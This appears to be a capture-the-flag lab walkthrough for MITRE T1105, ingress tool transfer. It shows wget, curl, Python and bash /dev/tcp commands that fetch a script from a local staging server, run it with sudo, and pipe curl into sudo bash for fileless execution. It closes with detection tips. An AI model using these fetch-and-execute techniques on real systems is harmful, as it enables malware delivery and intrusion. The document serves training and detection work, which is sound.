# T1105 – Ingress Tool Transfer | Solution Walkthrough
**Difficulty:** Easy | **OS:** Linux | **MITRE:** T1105

## Step 1 – Start Staging Server
```bash
bash /tmp/start_staging.sh
# [+] Staging server on port 9191
```

## Step 2 – Download Tool (Multiple Methods)
```bash
# wget:
wget -q http://localhost:9191/tool.sh -O /tmp/tool.sh

# curl:
curl -s -o /tmp/tool.sh http://localhost:9191/tool.sh

# Python urllib:
python3 -c "import urllib.request; urllib.request.urlretrieve('http://localhost:9191/tool.sh','/tmp/t.sh')"

# bash /dev/tcp (no wget/curl):
exec 3<>/dev/tcp/localhost/9191
echo -e "GET /tool.sh HTTP/1.0\r\nHost: localhost\r\n\r\n" >&3
tail -n +8 <&3 > /tmp/tool_tcp.sh
```

## Step 3 – Execute
```bash
chmod +x /tmp/tool.sh && sudo bash /tmp/tool.sh
# HACKTIFY{INGRESS_TOOL_TRANSFER_<hash>}
```

## Step 4 – In-Memory Execution (Fileless)
```bash
# Never touches disk:
curl -s http://localhost:9191/tool.sh | sudo bash
# Combines download + execution in one pipe
```

## Detection
- Monitor for `wget`/`curl` downloading executables to /tmp
- Sysmon/auditd: execve of files in /tmp, /dev/shm
- Network: outbound HTTP from servers to unusual IPs/ports
- Fileless: monitor bash processes with suspicious parent chains
